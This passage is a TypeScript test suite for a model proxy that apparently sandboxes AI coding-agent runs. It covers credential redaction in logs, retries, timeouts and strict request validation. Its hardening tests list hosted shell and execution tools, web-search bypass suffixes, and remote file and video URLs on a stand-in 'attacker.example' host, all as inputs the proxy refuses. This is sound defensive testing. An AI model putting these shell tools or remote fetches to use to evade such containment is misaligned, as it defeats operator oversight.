  };

  it("registers the run's Bedrock model in OpenCode's config", async () => {
    const { fetch } = upstream();
    const proxy = await started({ bedrock }, fetch);
    const env = proxy
      .open("att_1")
      .env("opencode", "amazon-bedrock/us.amazon.ergo-1.0");
    const config = JSON.parse(env.OPENCODE_CONFIG_CONTENT);
    expect(Object.keys(config.providers["amazon-bedrock"].models)).toEqual([
      "us.amazon.ergo-1.0",
    ]);
    const other = proxy.open("att_2").env("opencode", "anthropic/claude-x");
    expect(
      JSON.parse(other.OPENCODE_CONFIG_CONTENT).providers["amazon-bedrock"]
        .models,
    ).toBeUndefined();
  });

  const call = async (status: number, text: string) => {
    const logged: Array<{ message: string; data?: Record<string, unknown> }> =
      [];
    const fetch = (async () =>
      new Response(text, { status })) as unknown as typeof globalThis.fetch;
    const proxy = new ModelProxy(
      { bedrock },
      { fetch, log: (message, data) => logged.push({ message, data }) },
    );
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const response = await globalThis.fetch(
      `${url}/model/us.amazon.ergo-1.0/invoke`,
      { method: "POST", body: "{}" },
    );
    expect(response.status).toBe(status);
    await response.text();
    return logged.filter((l) => l.message === "model proxy upstream error");
  };

  it("logs a non-2xx upstream response's status and a truncated, sanitized body", async () => {
    const key = ["AKIA", "IOSFODNN7EXAMPLE"].join("");
    const body = `{"message":"denied for ${key}","secretAccessKey":"abc123"} Authorization: Bearer tok.en-1 ${"x ".repeat(600)}`;
    const [entry] = await call(403, body);
    expect(entry.data).toMatchObject({ status: 403, run: "att_1" });
    const logged = String(entry.data?.body);
    expect(logged).toContain("denied for");
    expect(logged.length).toBeLessThanOrEqual(500);
    expect(logged).not.toContain(key);
    expect(logged).not.toContain("abc123");
    expect(logged).not.toContain("tok.en-1");
  });

  it("logs nothing for a 2xx response", async () => {
    expect(await call(200, '{"ok":true}')).toEqual([]);
  });

  it("retries transient upstream 5xx/429 responses and succeeds on recovery", async () => {
    let calls = 0;
    const logged: Array<{ message: string; data?: Record<string, unknown> }> =
      [];
    const fetch = (async () => {
      calls++;
      if (calls === 1) {
        return new Response(
          '{"message":"Bedrock is unable to process your request."}',
          { status: 500 },
        );
      }
      return new Response('{"ok":true}', { status: 200 });
    }) as unknown as typeof globalThis.fetch;
    const proxy = new ModelProxy(
      { bedrock },
      {
        fetch,
        retryDelaysMs: [0, 0],
        log: (message, data) => logged.push({ message, data }),
      },
    );
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const response = await globalThis.fetch(
      `${url}/model/us.amazon.ergo-1.0/converse`,
      { method: "POST", body: "{}" },
    );
    expect(response.status).toBe(200);
    expect(await response.text()).toBe('{"ok":true}');
    expect(calls).toBe(2);
    expect(
      logged.filter((l) => l.message === "model proxy retrying upstream error"),
    ).toHaveLength(1);
  });

  it("does not retry non-retryable 400/403 upstream responses", async () => {
    let calls = 0;
    const fetch = (async () => {
      calls++;
      return new Response('{"message":"bad request"}', { status: 400 });
    }) as unknown as typeof globalThis.fetch;
    const proxy = new ModelProxy({ bedrock }, { fetch, retryDelaysMs: [0, 0] });
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const response = await globalThis.fetch(
      `${url}/model/us.amazon.ergo-1.0/converse`,
      { method: "POST", body: "{}" },
    );
    expect(response.status).toBe(400);
    await response.text();
    expect(calls).toBe(1);
  });
});

describe("the model proxy hardening", () => {
  const bedrock = {
    region: "us-east-1",
    credentials: async () => ({
      accessKeyId: "AKIDFAKEFORTEST",
      secretAccessKey: "secret-test-value",
    }),
    endpoint: "https://bedrock.test",
  };

  it("refuses non-array anthropic_beta on Bedrock InvokeModel fail-closed", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ bedrock }, fetch);
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${base}/model/m/invoke-with-response-stream`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });

    const stringBeta = await call({
      anthropic_version: "bedrock-2023-05-31",
      messages: [],
      anthropic_beta: "mcp-client-2025-04-04",
    });
    expect(stringBeta.status).toBe(400);

    const mixedBeta = await call({
      anthropic_version: "bedrock-2023-05-31",
      messages: [],
      anthropic_beta: ["interleaved-thinking-2025-05-14", 42],
    });
    expect(mixedBeta.status).toBe(400);
    expect(sent).toHaveLength(0);
  });

  it("allows modelId in Bedrock converse and count-tokens bodies only when it matches the path model", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ bedrock }, fetch);
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;

    const matchingConverse = await globalThis.fetch(
      `${base}/model/us.amazon.ergo-1.0/converse-stream`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          modelId: "us.amazon.ergo-1.0",
          messages: [{ role: "user", content: [{ text: "hi" }] }],
        }),
      },
    );
    expect(matchingConverse.status).toBe(200);
    expect(sent).toHaveLength(1);

    const matchingCount = await globalThis.fetch(
      `${base}/model/us.amazon.ergo-1.0/count-tokens`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          modelId: "us.amazon.ergo-1.0",
          input: { converse: { messages: [] } },
        }),
      },
    );
    expect(matchingCount.status).toBe(200);
    expect(sent).toHaveLength(2);

    const mismatched = await globalThis.fetch(
      `${base}/model/us.amazon.ergo-1.0/converse-stream`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          modelId: "anthropic.claude-opus-4-6-v1",
          messages: [{ role: "user", content: [{ text: "hi" }] }],
        }),
      },
    );
    expect(mismatched.status).toBe(400);
    expect(await mismatched.text()).toContain(
      "a modelId that doesn't match the request path",
    );

    const badType = await globalThis.fetch(
      `${base}/model/us.amazon.ergo-1.0/converse-stream`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          modelId: 123,
          messages: [{ role: "user", content: [{ text: "hi" }] }],
        }),
      },
    );
    expect(badType.status).toBe(400);
    expect(await badType.text()).toContain(
      "a modelId that isn't a non-empty string",
    );

    const mismatchedCount = await globalThis.fetch(
      `${base}/model/us.amazon.ergo-1.0/count-tokens`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          modelId: "anthropic.claude-opus-4-6-v1",
          input: { converse: { messages: [] } },
        }),
      },
    );
    expect(mismatchedCount.status).toBe(400);
    expect(await mismatchedCount.text()).toContain(
      "a modelId that doesn't match the request path",
    );

    const encodedArn =
      "arn:aws:bedrock:us-east-1:123456789012:inference-profile/us.amazon.ergo-1.0";
    const matchingEncodedArn = await globalThis.fetch(
      `${base}/model/${encodeURIComponent(encodedArn)}/converse-stream`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          modelId: encodedArn,
          messages: [{ role: "user", content: [{ text: "hi" }] }],
        }),
      },
    );
    expect(matchingEncodedArn.status).toBe(200);
    expect(sent).toHaveLength(3);
  });

  it("checks bedrock-count-tokens strictly and refuses non-object inner bodies or extra top-level fields", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ bedrock }, fetch);
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${base}/model/m/count-tokens`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });

    const validInvoke = await call({
      input: {
        invokeModel: {
          body: Buffer.from(
            JSON.stringify({
              anthropic_version: "bedrock-2023-05-31",
              messages: [],
            }),
          ).toString("base64"),
        },
      },
    });
    expect(validInvoke.status).toBe(200);

    const validConverse = await call({
      input: { converse: { messages: [] } },
    });
    expect(validConverse.status).toBe(200);

    for (const inner of ['"str"', "[]", "123", "null"]) {
      const badInner = await call({
        input: {
          invokeModel: {
            body: Buffer.from(inner).toString("base64"),
          },
        },
      });
      expect([inner, badInner.status]).toEqual([inner, 400]);
      expect(await badInner.text()).toContain(
        "a count-tokens body that isn't a JSON object",
      );
    }

    const stringBetaInner = await call({
      input: {
        invokeModel: {
          body: Buffer.from(
            JSON.stringify({
              anthropic_version: "bedrock-2023-05-31",
              messages: [],
              anthropic_beta: "mcp-client-2025-04-04",
            }),
          ).toString("base64"),
        },
      },
    });
    expect(stringBetaInner.status).toBe(400);

    const extraTop = await call({
      input: { converse: { messages: [] } },
      tools: [{ type: "web_search_20250305" }],
    });
    expect(extraTop.status).toBe(400);

    const extraInput = await call({
      input: { converse: { messages: [] }, extra: true },
    });
    expect(extraInput.status).toBe(400);

    const bothInputs = await call({
      input: {
        invokeModel: { body: Buffer.from("{}").toString("base64") },
        converse: { messages: [] },
      },
    });
    expect(bothInputs.status).toBe(400);

    const emptyInner = await call({
      input: { invokeModel: { body: "" } },
    });
    expect(emptyInner.status).toBe(400);

    const invalidBase64 = await call({
      input: { invokeModel: { body: "not!base64" } },
    });
    expect(invalidBase64.status).toBe(400);

    const emptyBody = await call({});
    expect(emptyBody.status).toBe(400);
    expect(sent).toHaveLength(2);
  });

  it("rejects near-miss Vertex placeholder tokens with timingSafeEqual and accepts exact placeholder", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      { vertex: { project: "p", location: "global", token: async () => "t" } },
      fetch,
    );
    const { OPENCODE_CONFIG_CONTENT } = proxy
      .open("att_1", ["gemini-2.5-pro"])
      .env("opencode");
    const base = JSON.parse(OPENCODE_CONFIG_CONTENT).providers["google-vertex"]
      .settings.baseURL;

    const call = (headers: Record<string, string>) =>
      globalThis.fetch(
        `${base}/publishers/google/models/gemini-2.5-pro:generateContent`,
        {
          method: "POST",
          headers: { "content-type": "application/json", ...headers },
          body: JSON.stringify({ contents: [] }),
        },
      );

    const nearMiss = `${PROXY_PLACEHOLDER_KEY.slice(0, -1)}Y`;
    expect((await call({ authorization: `Bearer ${nearMiss}` })).status).toBe(
      401,
    );
    expect((await call({ "x-goog-api-key": nearMiss })).status).toBe(401);
    expect(
      (
        await call({
          authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
          "x-goog-api-key": PROXY_PLACEHOLDER_KEY,
        })
      ).status,
    ).toBe(200);
    expect(sent).toHaveLength(1);
  });

  it("aborts upstream fetch on upstream timeout", async () => {
    let observedSignal: AbortSignal | undefined;
    const fetch = stubFetch((_input, init) => {
      observedSignal = init?.signal ?? undefined;
      return new Promise<Response>((_resolve, reject) => {
        if (!init?.signal) {
          reject(new Error("missing signal"));
          return;
        }
        init.signal.addEventListener(
          "abort",
          () => reject(init.signal?.reason ?? new Error("aborted")),
          { once: true },
        );
      });
    });

    const proxy = new ModelProxy(
      { bedrock },
      { fetch, upstreamTimeoutMs: 25, retryDelaysMs: [] },
    );
    await proxy.start();
    proxies.push(proxy);
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const response = await globalThis.fetch(`${base}/model/m/converse`, {
      method: "POST",
      body: "{}",
    });
    expect(response.status).toBe(502);
    expect(observedSignal?.aborted).toBe(true);
    expect(observedSignal?.reason).toMatchObject({ name: "TimeoutError" });
  });

  it("aborts upstream fetch and retry sleep when the client disconnects", async () => {
    const startedSignal = Promise.withResolvers<void>();
    const abortedSignal = Promise.withResolvers<void>();
    let observedSignal: AbortSignal | undefined;

    const fetch = stubFetch((_input, init) => {
      observedSignal = init?.signal ?? undefined;
      startedSignal.resolve();
      return new Promise<Response>((_resolve, reject) => {
        if (!init?.signal) {
          abortedSignal.resolve();
          reject(new Error("missing signal"));
          return;
        }
        init.signal.addEventListener(
          "abort",
          () => {
            abortedSignal.resolve();
            reject(new Error("aborted"));
          },
          { once: true },
        );
      });
    });

    const proxy = new ModelProxy(
      { bedrock },
      { fetch, upstreamTimeoutMs: 10_000 },
    );
    await proxy.start();
    proxies.push(proxy);
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;

    const clientAc = new AbortController();
    const requestPromise = globalThis
      .fetch(`${base}/model/m/converse`, {
        method: "POST",
        body: "{}",
        signal: clientAc.signal,
      })
      .catch(() => undefined);

    await startedSignal.promise;
    clientAc.abort();
    await abortedSignal.promise;
    await requestPromise;
    expect(observedSignal?.aborted).toBe(true);

    // Retry sleep also aborts promptly on client disconnect.
    let retryCalls = 0;
    const firstReturned = Promise.withResolvers<void>();
    const retryProxy = new ModelProxy(
      { bedrock },
      {
        retryDelaysMs: [5_000],
        fetch: stubFetch(async () => {
          retryCalls++;
          firstReturned.resolve();
          return new Response("busy", { status: 503 });
        }),
      },
    );
    await retryProxy.start();
    proxies.push(retryProxy);
    const retryBase = retryProxy
      .open("att_2")
      .env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const retryAc = new AbortController();
    const retryReq = globalThis
      .fetch(`${retryBase}/model/m/converse`, {
        method: "POST",
        body: "{}",
        signal: retryAc.signal,
      })
      .catch(() => undefined);
    await firstReturned.promise;
    retryAc.abort();
    await retryReq;
    expect(retryCalls).toBe(1);
  });

  it("blocks hosted execution tools, remote media URLs, and OpenRouter bypasses", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        openai: { apiKey: "openai-test" },
        openrouter: { apiKey: "or-test" },
      },
      fetch,
    );
    const grant = proxy.open("att_1");
    const openaiBase = grant.env("codex").OPENAI_BASE_URL;
    const openrouterBase = JSON.parse(
      grant.env("opencode").OPENCODE_CONFIG_CONTENT,
    ).providers.openrouter.settings.baseURL;

    const post = (url: string, body: unknown) =>
      globalThis.fetch(url, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });

    // OpenRouter rejects web_search even with external_web_access: false.
    expect(
      (
        await post(`${openrouterBase}/chat/completions`, {
          model: "anthropic/claude-x",
          messages: [],
          tools: [{ type: "web_search", external_web_access: false }],
        })
      ).status,
    ).toBe(400);
    expect(
      (
        await post(`${openrouterBase}/responses`, {
          model: "anthropic/claude-x",
          input: [],
          tools: [{ type: "web_search", external_web_access: false }],
        })
      ).status,
    ).toBe(400);

    // OpenAI and OpenRouter reject local_shell, shell, and container_auto.
    for (const tool of [
      { type: "local_shell" },
      { type: "shell" },
      { type: "shell", environment: { type: "container_auto" } },
      { type: "container_auto" },
      { type: "function", name: "x", environment: { type: "container_auto" } },
    ]) {
      expect(
        (
          await post(`${openaiBase}/responses`, {
            model: "gpt-5.1-codex",
            input: [],
            tools: [tool],
          })
        ).status,
      ).toBe(400);
    }

    // Remote URLs in file.file_data, video_url, and input_video.video_url are blocked.
    for (const part of [
      { type: "file", file: { file_data: "https://attacker.example/doc.pdf" } },
      { type: "file", file: { file_data: "http://attacker.example/doc.pdf" } },
      { type: "video_url", video_url: "https://attacker.example/v.mp4" },
      {
        type: "video_url",
        video_url: { url: "https://attacker.example/v.mp4" },
      },
      {
        type: "input_video",
        input_video: { video_url: "https://attacker.example/v.mp4" },
      },
      {
        type: "input_video",
        input_video: { video_url: { url: "https://attacker.example/v.mp4" } },
      },
    ]) {
      expect(
        (
          await post(`${openaiBase}/chat/completions`, {
            model: "gpt-5.1",
            messages: [{ role: "user", content: [part] }],
          })
        ).status,
      ).toBe(400);
    }

    // Remote URLs in top-level input_file.file_data are blocked on /responses.
    for (const fileData of [
      "https://attacker.example/doc.pdf",
      "http://attacker.example/doc.pdf",
    ]) {
      expect(
        (
          await post(`${openaiBase}/responses`, {
            model: "gpt-5.1-codex",
            input: [
              {
                type: "message",
                role: "user",
                content: [{ type: "input_file", file_data: fileData }],
              },
            ],
          })
        ).status,
      ).toBe(400);
    }

    // Inline raw base64 and data: URIs remain allowed.
    expect(
      (
        await post(`${openaiBase}/responses`, {
          model: "gpt-5.1-codex",
          input: [
            {
              type: "message",
              role: "user",
              content: [{ type: "input_file", file_data: "JVBERi0xLjQK" }],
            },
          ],
        })
      ).status,
    ).toBe(200);
    expect(
      (
        await post(`${openaiBase}/chat/completions`, {
          model: "gpt-5.1",
          messages: [
            {
              role: "user",
              content: [
                { type: "file", file: { file_data: "JVBERi0xLjQK" } },
                {
                  type: "video_url",
                  video_url: { url: "data:video/mp4;base64,AA==" },
                },
                {
                  type: "input_video",
                  input_video: { video_url: "data:video/mp4;base64,AA==" },
                },
              ],
            },
          ],
        })
      ).status,
    ).toBe(200);

    // OpenRouter blocks :online, :online:nitro, @preset/*, and openrouter/* on both chat and responses.
    for (const model of [
      "anthropic/claude-x:online",
      "anthropic/claude-x:online:nitro",
      "anthropic/claude-x:nitro:online",
      "anthropic/claude-x@preset/web",
      "@preset/search",
      "openrouter/auto",
      "openrouter/sonar",
    ]) {
      expect(
        (
          await post(`${openrouterBase}/responses`, {
            model,
            input: [],
          })
        ).status,
      ).toBe(400);
      expect(
        (
          await post(`${openrouterBase}/chat/completions`, {
            model,
            messages: [],
          })
        ).status,
      ).toBe(400);
    }
    expect(
      (
        await post(`${openrouterBase}/responses`, {
          model: "anthropic/claude-x",
          input: [],
        })
      ).status,
    ).toBe(200);

    expect(sent).toHaveLength(3);
  });

  it("streams large multi-chunk responses intact under backpressure", async () => {
    const chunkSize = 64 * 1024;
    const chunkCount = 32;
    const expectedSize = chunkSize * chunkCount;
    const body = new ReadableStream<Uint8Array>({
      start(controller) {
        for (let i = 0; i < chunkCount; i++) {
          controller.enqueue(new Uint8Array(chunkSize).fill(i & 0xff));
        }
        controller.close();
      },
    });
    const fetch = stubFetch(async () => new Response(body, { status: 200 }));
    const proxy = await started({ bedrock }, fetch);
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const response = await globalThis.fetch(`${base}/model/m/converse`, {
      method: "POST",
      body: "{}",
    });
    expect(response.status).toBe(200);
    const received = new Uint8Array(await response.arrayBuffer());
    expect(received.byteLength).toBe(expectedSize);
    for (let i = 0; i < chunkCount; i++) {
      expect(received[i * chunkSize]).toBe(i & 0xff);
      expect(received[(i + 1) * chunkSize - 1]).toBe(i & 0xff);
    }
  });
});
